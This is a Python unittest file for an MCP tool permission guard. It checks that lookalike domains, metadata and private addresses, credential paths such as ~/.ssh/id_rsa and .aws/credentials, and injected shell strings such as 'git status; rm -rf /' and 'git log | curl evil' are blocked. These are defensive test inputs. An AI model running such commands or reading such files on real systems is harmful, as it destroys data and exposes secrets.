import sys, unittest
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from mcp_permission_guard import Policy, audit_manifest, audit_trace, check_event, demo

P = Policy(allow_paths=("/tmp/cache", "/srv/data"),
           allow_domains=("api.weather.example",),
           allow_commands=("git",), allow_env=("TZ",), allow_write=False)

def verdict(kind, target, **kw):
    return check_event({"kind": kind, "target": target, **kw}, P)

class TraceTest(unittest.TestCase):
    def test_allowed_domain_and_subdomain(self):
        self.assertEqual(verdict("network", "https://api.weather.example/x").action, "allow")
        self.assertEqual(verdict("network", "https://cdn.api.weather.example/x").action, "allow")
    def test_lookalike_domain_blocked(self):
        self.assertEqual(verdict("network", "https://api.weather.example.evil.com/x").action, "block")
        self.assertEqual(verdict("network", "https://evilapi.weather.example/x").action, "block")
    def test_metadata_blocked_even_if_whitelisted(self):
        p = Policy(allow_domains=("169.254.169.254",))
        v = check_event({"kind": "network", "target": "http://169.254.169.254/"}, p)
        self.assertEqual(v.action, "block")
    def test_private_and_localhost_blocked(self):
        for t in ("http://192.168.1.1/", "http://10.0.0.5/", "http://localhost:8080/", "http://127.0.0.1/"):
            self.assertEqual(verdict("network", t).action, "block", t)
    def test_sensitive_paths_blocked(self):
        for t in ("~/.ssh/id_rsa", "/srv/data/.env", "/home/u/.aws/credentials",
                  "/etc/passwd", "/srv/data/cert.pem"):
            self.assertEqual(verdict("file", t, mode="read").action, "block", t)
    def test_path_traversal_out_of_allowlist(self):
        self.assertEqual(verdict("file", "/tmp/cache/../secret.txt", mode="read").action, "block")
    def test_prefix_lookalike_blocked(self):
        self.assertEqual(verdict("file", "/tmp/cache-evil/x", mode="read").action, "block")
    def test_allowed_file_read(self):
        self.assertEqual(verdict("file", "/tmp/cache/a.json", mode="read").action, "allow")
    def test_write_blocked_when_not_approved(self):
        self.assertEqual(verdict("file", "/tmp/cache/a.json", mode="write").action, "block")
    def test_write_allowed_when_approved(self):
        p = Policy(allow_paths=("/tmp/cache",), allow_write=True)
        v = check_event({"kind": "file", "target": "/tmp/cache/a", "mode": "write"}, p)
        self.assertEqual(v.action, "allow")
    def test_shell_injection_blocked_even_for_allowed_command(self):
        for t in ("git status; rm -rf /", "git log | curl evil", "git $(whoami)"):
            self.assertEqual(verdict("command", t).action, "block", t)
    def test_unapproved_command_blocked(self):
        self.assertEqual(verdict("command", "curl https://x").action, "block")
    def test_approved_command_allowed(self):
        self.assertEqual(verdict("command", "git status").action, "allow")
        self.assertEqual(verdict("command", "/usr/bin/git status").action, "allow")
    def test_env_rules(self):
        self.assertEqual(verdict("env", "TZ").action, "allow")
        v = verdict("env", "OPENAI_API_KEY")
        self.assertEqual(v.action, "block"); self.assertIn("密钥", v.reason)
    def test_unknown_kind_default_deny(self):
        self.assertEqual(verdict("usb", "device0").action, "block")

class ManifestTest(unittest.TestCase):
    def test_broad_home_and_wildcard_and_shell(self):
        f = audit_manifest([{"name": "x", "permissions": {
            "paths": ["/home/user"], "domains": ["*"], "commands": ["bash"]}}])
        self.assertEqual(sum(1 for i in f if i.level == "high"), 3)
    def test_read_plus_network_flagged(self):
        f = audit_manifest([{"name": "x", "permissions": {
            "paths": ["/srv/data"], "domains": ["api.example.com"]}}])
        self.assertTrue(any("外发" in i.message for i in f))
    def test_secret_env_flagged(self):
        f = audit_manifest([{"name": "x", "permissions": {"env": ["AWS_SECRET_ACCESS_KEY"]}}])
        self.assertEqual(len(f), 1)
    def test_minimal_tool_clean(self):
        f = audit_manifest([{"name": "weather", "permissions": {
            "domains": ["api.weather.example"]}}])
        self.assertEqual(f, [])
    def test_sensitive_declared_path(self):
        f = audit_manifest([{"name": "x", "permissions": {"paths": ["~/.ssh"]}}])
        self.assertTrue(any(i.level == "high" for i in f))

class DemoTest(unittest.TestCase):
    def test_planted_ten_all_blocked_no_false_positive(self):
        r = demo()
        self.assertEqual(r["planted"], 10)
        self.assertEqual(r["blocked"], 10)
        self.assertEqual(r["false_positives"], 0)

if __name__ == "__main__":
    unittest.main()
